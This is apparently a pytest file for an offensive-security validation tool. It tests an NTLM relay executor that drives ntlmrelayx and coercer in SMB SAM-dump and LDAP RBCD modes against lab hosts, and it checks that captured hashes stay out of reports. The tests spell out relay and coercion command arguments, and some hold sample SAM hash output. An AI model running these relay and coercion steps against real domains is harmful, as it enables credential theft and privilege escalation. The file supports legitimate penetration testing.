def test_framework_listener_without_local_route_stops_before_tools(
    tmp_path, monkeypatch, technique, finding
):
    from purplesploit.validation import netresolve

    monkeypatch.setattr(netresolve, "routed_listener_ip", lambda _dc: "")
    runner, pm = _relay_runner(), _FakePM()
    unc = technique == "UNCONSTRAINED-DELEG"
    receipt = get_executor(technique).run(
        _ctx(_unc_cfg() if unc else _cfg(), runner, tmp_path, pm), finding(),
        overrides=_unc_overrides() if unc else None,
    )
    assert receipt["complete"] is False
    assert "listener_address_unavailable" in receipt["errors"]
    assert not runner.calls and not pm.started


def _assert_relay_outcome(receipt, classification):
    succeeded = classification == "action_succeeded"
    assert receipt["terminal_fact"]["classification"] == classification
    assert receipt["terminal_fact"]["ok"] is succeeded
    assert receipt["complete"] is succeeded
    assert receipt["terminal_fact"]["proof_token"]
    assert receipt["terminal_fact"]["mode_proven"] is True
    assert receipt["errors"] == ([] if succeeded else [classification])


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
@pytest.mark.parametrize("trigger", [
    RunResult(None, timed_out=True, error="timeout"),
    RunResult(None, error="missing tool"),
])
def test_relay_classifies_coerce_not_fired(tmp_path, mode, trigger):
    pm = _FakePM(reads=["[*] Servers started, waiting for connections"])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(trigger), tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides(mode))
    _assert_relay_outcome(receipt, "coerce_not_fired")
    assert next(s for s in receipt["steps"] if s["name"] == "coerce_trigger")["ok"] is False
    assert pm.stopped == ["h1"]


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
def test_relay_classifies_no_auth_landed(tmp_path, mode):
    pm = _FakePM(reads=["[*] Servers started, waiting for connections"])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides(mode))
    _assert_relay_outcome(receipt, "no_auth_landed")
    assert next(s for s in receipt["steps"] if s["name"] == "coerce_trigger")["ok"] is True
    assert receipt["mutation"]["applied"] is False


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
@pytest.mark.parametrize("marker", [
    "Authenticating against {protocol}://srv02 as NORTH/DC01$ SUCCEED",
    "authenticating AGAINST {protocol}://srv02 as NORTH/DC01$ SUCCEED",
    "SMBD-Thread-3: Connection from 10.0.0.11",
    "[*] (SMB): Authenticating connection from NORTH/DC01$@10.0.0.11 against {protocol}://srv02 SUCCEED [1]",
])
def test_relay_classifies_action_denied(tmp_path, mode, marker):
    protocol = "ldap" if mode == "ldap_rbcd" else "smb"
    pm = _FakePM(reads=[marker.format(protocol=protocol) + "\nAccess denied"])
    runner = _relay_runner()
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), runner, tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides(mode))
    _assert_relay_outcome(receipt, "action_denied")
    assert receipt["mutation"]["applied"] is False
    assert [c[0] for c in runner.calls] == (
        ["bloodyAD", "coercer", "bloodyAD"] if mode == "ldap_rbcd" else ["coercer"])


def test_relay_rejected_auth_is_not_a_relayed_session(tmp_path):
    pm = _FakePM(reads=[
        "[*] (SMB): Received connection from 10.0.0.11, attacking target smb://srv02\n"
        "[-] (SMB): Authenticating against smb://srv02 as NORTH/SRV02$ FAILED"
    ])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm),
        _relay_finding(), overrides={"mode": "smb_sam"})
    _assert_relay_outcome(receipt, "relay_auth_failed")
    assert receipt["terminal_fact"]["predicate"] == (
        "authentication reached the relay target but was rejected")


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
def test_relay_classifies_action_succeeded(tmp_path, mode):
    def loot_on_start(argv, cwd):
        if mode == "smb_sam":
            _write_loot(cwd)
    pm = _FakePM(reads=[_LDAP_AUTH + "Delegation rights modified successfully!" if mode == "ldap_rbcd"
                       else "Dumping SAM hashes"], on_start=loot_on_start)
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides(mode))
    _assert_relay_outcome(receipt, "action_succeeded")
    assert receipt["terminal_fact"]["kind"] == (
        "rbcd_access" if mode == "ldap_rbcd" else "replication_dump")
    assert receipt["mutation"]["applied"] is (mode == "ldap_rbcd")
    assert receipt["mutation"]["rollback"]["verified"] is (mode == "ldap_rbcd")


def test_relay_accepts_complete_sam_record_from_private_listener_stream(tmp_path):
    nt = "b" * 32
    pm = _FakePM(reads=[
        "[*] (SMB): Authenticating connection from NORTH/DC01$@10.0.0.11 "
        "against smb://srv02 SUCCEED [1]\n"
        "[*] smb://NORTH/DC01$@srv02 [1] -> Dumping local SAM hashes "
        "(uid:rid:lmhash:nthash)\n"
        "Administrator:500:" + "a" * 32 + ":" + nt + ":::\n"
    ])
    ctx = _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm)
    result = get_executor("NTLM-RELAY").run_composable(
        ctx, _relay_finding(), overrides={"mode": "smb_sam"})
    receipt = result.receipt
    _assert_relay_outcome(receipt, "action_succeeded")
    assert not list((tmp_path / "loot").glob("*"))
    assert any(r.value == nt for r in ctx._last_artifact["_reveal"])
    credentials = [c for c in result.capabilities if isinstance(c, Credential)]
    assert any(c.value == nt and c.auth_scope == "local" and c.auth_host == "srv02.north.sevenkingdoms.local"
               for c in credentials)
    assert nt not in json.dumps(receipt)


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
def test_relay_partial_signal_timeout_is_inconclusive(tmp_path, mode):
    pm = _FakePM(reads=["SMBD-Thread-3: Authenticating"])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides(mode))
    _assert_relay_outcome(receipt, "inconclusive")


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
def test_relay_listener_serves_only_required_transport(tmp_path, mode):
    pm = _FakePM()
    get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides(mode))
    argv, = pm.started
    assert {"--no-wcf-server", "--no-raw-server", "--no-rpc-server",
            "--no-winrm-server", "--no-mssql-server", "--no-rdp-server"} <= set(argv)
    assert ("--no-http-server" in argv) is (mode == "smb_sam")
    assert ("--no-smb-server" in argv) is (mode == "ldap_rbcd")
    assert argv[argv.index("-t") + 1].startswith("ldap://" if mode == "ldap_rbcd" else "smb://")


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
@pytest.mark.parametrize("classification", [
    "coerce_not_fired", "no_auth_landed", "action_denied", "action_succeeded", "inconclusive",
])
def test_relay_secret_payload_never_enters_receipt_or_token(tmp_path, mode, classification):
    tokens = []
    for index, payload in enumerate([
        "aad3b435b51404eeaad3b435b51404ee:deadbeefdeadbeefdeadbeefdeadbeef P@ssw0rd!",
        "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb:cafebabecafebabecafebabecafebabe DifferentPassword!",
    ]):
        out_dir = tmp_path / str(index)
        marker = {
            "coerce_not_fired": "",
            "no_auth_landed": "[*] Servers started",
            "action_denied": "Authenticating against ldap://srv02 as NORTH/DC01$ SUCCEED",
            "action_succeeded": _LDAP_AUTH + "Delegation rights modified successfully!",
            "inconclusive": "SMBD-Thread-3: Authenticating",
        }[classification]
        if classification == "action_succeeded" and mode == "smb_sam":
            _write_loot(out_dir)
        trigger = RunResult(None, stdout=payload, stderr=payload, timed_out=True, error=payload) \
            if classification == "coerce_not_fired" else RunResult(1, stdout=payload, stderr=payload)
        runner = _relay_runner(trigger)
        pm = _FakePM(reads=[marker + "\n" + payload])
        receipt = get_executor("NTLM-RELAY").run(
            _ctx(_cfg(tool_timeout_s=0, password="P@ssw0rd!"), runner, out_dir, pm),
            _relay_finding(), overrides=_relay_overrides(mode))
        _assert_relay_outcome(receipt, classification)
        blob = json.dumps(receipt)
        for secret in payload.replace(":", " ").split() + ["P@ssw0rd!"]:
            assert secret not in blob
        tokens.append(receipt["terminal_fact"]["proof_token"])
    assert tokens[0] == tokens[1]


@pytest.mark.parametrize("proven_mode", ["smb_sam", "ldap_rbcd"])
def test_relay_mode_proven_is_independent_of_class_flag(tmp_path, monkeypatch, proven_mode):
    from purplesploit.validation.executors.ntlm_relay import MODE_PROVEN
    executor = get_executor("NTLM-RELAY")
    monkeypatch.setattr(executor, "verified_recipe", True)
    for mode in ("smb_sam", "ldap_rbcd"):
        monkeypatch.setitem(MODE_PROVEN, mode, False)
    monkeypatch.setitem(MODE_PROVEN, proven_mode, True)
    for mode in ("smb_sam", "ldap_rbcd"):
        receipt = executor.run(
            _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path / mode, _FakePM()),
            _relay_finding(), overrides=_relay_overrides(mode))
        assert receipt["terminal_fact"]["mode_proven"] is (mode == proven_mode)
        assert receipt["executor"]["verified_recipe"] is (mode == proven_mode)


def test_relay_recipe_readiness_is_bound_to_selected_mode(tmp_path):
    from purplesploit.validation import discovery

    ctx = _ctx(_cfg(), _relay_runner(), tmp_path, _FakePM())
    finding = _relay_finding()
    executor = get_executor("NTLM-RELAY")
    assert executor.verified_recipe is True
    for mode in ("smb_sam", "ldap_rbcd"):
        plan = executor.plan(ctx, finding, _relay_overrides(mode))
        verdict = discovery._make_verdict(
            ctx, finding, viable=True, unknown=False, reason="fixture",
            evidence={}, allow=True, overrides=_relay_overrides(mode))
        assert plan.verified_recipe is True
        assert plan.mutating is (mode == "ldap_rbcd")
        assert verdict.verified_recipe is True
        assert verdict.mutating is (mode == "ldap_rbcd")
        assert verdict.eligible_for_autoexploit is True
    unbound = executor.plan(ctx, finding, {"mode": "ldap_rbcd"})
    assert unbound.verified_recipe is False
    gated = discovery._make_verdict(
        ctx, finding, viable=True, unknown=False, reason="fixture",
        evidence={}, allow=False, overrides=_relay_overrides("ldap_rbcd"))
    assert gated.eligible_for_autoexploit is False


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
def test_relay_classifies_session_from_final_listener_output(tmp_path, mode):
    # The poll sees no signal; stop drains the session marker before classification.
    pm = _FakePM(reads=["", "Authenticating against smb://srv02 as NORTH/DC01$ SUCCEED"])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides(mode))
    _assert_relay_outcome(receipt, "action_denied")


def test_relay_rbcd_success_from_final_listener_output(tmp_path):
    pm = _FakePM(reads=["", _LDAP_AUTH + "Delegation rights modified successfully!"])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides("ldap_rbcd"))
    _assert_relay_outcome(receipt, "action_succeeded")
    assert receipt["mutation"]["rollback"]["verified"] is True


def test_relay_rbcd_observed_after_failed_trigger_still_rolls_back(tmp_path):
    pm = _FakePM(reads=[_LDAP_AUTH + "Delegation rights modified successfully!"])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(RunResult(None, timed_out=True)), tmp_path, pm),
        _relay_finding(), overrides=_relay_overrides("ldap_rbcd"))
    _assert_relay_outcome(receipt, "coerce_not_fired")
    assert receipt["mutation"]["applied"] is True
    assert receipt["mutation"]["rollback"]["verified"] is True


# ============================================================ Relay external listener
@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
@pytest.mark.parametrize("endpoint", ["10.0.0.250", "10.0.0.250:1445"])
def test_relay_external_listener_dispatch_and_preview(tmp_path, mode, endpoint):
    import shlex
    pm = _FakePM(reads=["Delegation rights modified successfully!"])
    runner = _relay_runner()
    ctx = _ctx(_cfg(), runner, tmp_path, pm)
    executor = get_executor("NTLM-RELAY")
    actual_endpoint = "relaybox" if mode == "ldap_rbcd" else endpoint
    overrides = _relay_overrides(mode, external_listener=actual_endpoint,
                                 listener_host="ignored", victim_dc="dc02",
                                 method="dfscoerce")
    plan = executor.plan(ctx, _relay_finding(), overrides)
    argv = shlex.split(plan.steps_preview[0].split(": ", 1)[1])
    assert argv[:3] == ["impacket-ntlmrelayx", "-t",
                        ("ldap://" if mode == "ldap_rbcd" else "smb://") + _relay_finding().host]
    if mode == "ldap_rbcd":
        assert "--delegate-access" in argv and "-l" not in argv
        assert "--no-smb-server" in argv and "--http-port" in argv
    else:
        assert "-smb2support" in argv and "--no-http-server" in argv
        assert argv[argv.index("-l") + 1] == str(tmp_path / "loot")
    if ":" in endpoint and mode == "smb_sam":
        assert argv[argv.index("--smb-port") + 1] == "1445"
    else:
        assert "--smb-port" not in argv
    assert "coercer coerce" in plan.steps_preview[1]
    assert f"-l {actual_endpoint} -t dc02" in plan.steps_preview[1]
    assert _cfg().password not in " ".join(plan.steps_preview)

    receipt = executor.run(ctx, _relay_finding(), overrides)
    _assert_relay_outcome(receipt, "coercion_dispatched_external")
    assert receipt["terminal_fact"]["kind"] == (
        "rbcd_access" if mode == "ldap_rbcd" else "replication_dump")
    assert actual_endpoint in receipt["terminal_fact"]["predicate"]
    assert "operator's ntlmrelayx" in receipt["terminal_fact"]["predicate"]
    assert {s["name"] for s in receipt["steps"]} == {"external_listener", "coerce_trigger"}
    assert all(s["ok"] for s in receipt["steps"])
    assert pm.started == pm.stopped == [] and pm._ri == 0
    trigger = next(call for call in runner.calls if call[0] == "coercer")
    assert trigger[trigger.index("-l") + 1] == actual_endpoint
    assert trigger[trigger.index("-t") + 1] == "dc02"
    assert trigger[trigger.index("--filter-method-name") + 1] == "NetrDfsRemoveStdRoot"
    assert receipt["mutation"]["applied"] is False
    assert receipt["mutation"]["rollback"]["performed"] is False


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
@pytest.mark.parametrize("trigger", [RunResult(None, timed_out=True), RunResult(None, error="absent")])
def test_relay_external_listener_trigger_not_fired(tmp_path, mode, trigger):
    pm = _FakePM()
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(), _relay_runner(trigger), tmp_path, pm), _relay_finding(),
        overrides=_relay_overrides(mode, external_listener=(
            "relaybox" if mode == "ldap_rbcd" else "10.0.0.250")))
    _assert_relay_outcome(receipt, "coerce_not_fired")
    assert pm.started == pm.stopped == []


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
def test_relay_empty_external_listener_preserves_r1(tmp_path, mode):
    pm = _FakePM(reads=["Authenticating against smb://srv02 as NORTH/DC01$ SUCCEED"])
    receipt = get_executor("NTLM-RELAY").run(
        _ctx(_cfg(tool_timeout_s=0), _relay_runner(), tmp_path, pm), _relay_finding(),
        overrides=_relay_overrides(mode, external_listener=""))
    _assert_relay_outcome(receipt, "action_denied")
    assert len(pm.started) == 1 and pm.stopped == ["h1"]


@pytest.mark.parametrize("mode", ["smb_sam", "ldap_rbcd"])
@pytest.mark.parametrize("fired", [True, False])
def test_relay_external_secret_guard(tmp_path, mode, fired):
    tokens = []
    for payload in ("externalSecretOne deadbeef", "externalSecretTwo cafebabe"):
        pm = _FakePM(reads=[payload])
        trigger = RunResult(1, stdout=payload, stderr=payload,
                            error=None if fired else payload)
        receipt = get_executor("NTLM-RELAY").run(
            _ctx(_cfg(), _relay_runner(trigger), tmp_path, pm), _relay_finding(),
            overrides=_relay_overrides(mode, external_listener=(
                "relaybox" if mode == "ldap_rbcd" else "10.0.0.250")))
        _assert_relay_outcome(receipt, "coercion_dispatched_external" if fired else "coerce_not_fired")
        blob = json.dumps(receipt)
        assert all(secret not in blob for secret in payload.split())
        assert _cfg().password not in blob
        tokens.append(receipt["terminal_fact"]["proof_token"])
        assert pm.started == pm.stopped == []
    assert tokens[0] == tokens[1]
